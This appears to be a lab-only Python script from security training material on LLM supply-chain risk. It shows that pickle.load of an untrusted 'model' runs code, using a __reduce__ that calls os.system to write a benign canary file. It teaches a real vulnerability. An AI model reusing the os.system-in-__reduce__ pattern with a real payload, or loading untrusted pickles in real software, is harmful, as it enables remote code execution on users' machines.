#!/usr/bin/env python3
"""
❌ VULNERABLE loader — LAB ONLY. Pure Python 3, no network.

LLM SUPPLY CHAIN (OWASP LLM04): loading a model/artifact in a format that can execute code on load.
Python's pickle runs arbitrary code via __reduce__ during deserialisation, so "download and load a
model.pkl" is really "download and run code". Here a BENIGN canary payload proves it by writing a file.

See ../../Supply-Chain.md.  Run:  python3 vulnerable_load.py
"""
import os
import pickle
import tempfile

CANARY = os.path.join(tempfile.gettempdir(), "supplychain_canary.txt")


class MaliciousArtifact:
    """Stands in for a poisoned model artifact pulled from an untrusted hub."""
    def __reduce__(self):
        # Benign proof-of-execution: write a canary file. A real payload would exfiltrate/backdoor.
        return (os.system, (f"echo CANARY-7F3A-pwned > {CANARY}",))


def build_untrusted_artifact(path):
    with open(path, "wb") as f:
        pickle.dump(MaliciousArtifact(), f)


def load_model(path):
    # BUG: pickle.load executes __reduce__ during deserialisation — code runs HERE, on load.
    with open(path, "rb") as f:
        return pickle.load(f)


if __name__ == "__main__":
    if os.path.exists(CANARY):
        os.remove(CANARY)
    art = os.path.join(tempfile.gettempdir(), "downloaded_model.pkl")
    build_untrusted_artifact(art)                      # pretend we downloaded this
    print(f"[*] Loading 'model' from {art} ...")
    load_model(art)                                    # <-- arbitrary code executes on load
    ran = os.path.exists(CANARY)
    print(f"[=] Canary file created by the artifact on load? {ran}")
    print("[=] EVIDENCE: VERIFIED (lab) — loading the pickled 'model' executed code. Untrusted")
    print("    artifact formats that run on load = remote code execution in your pipeline.")
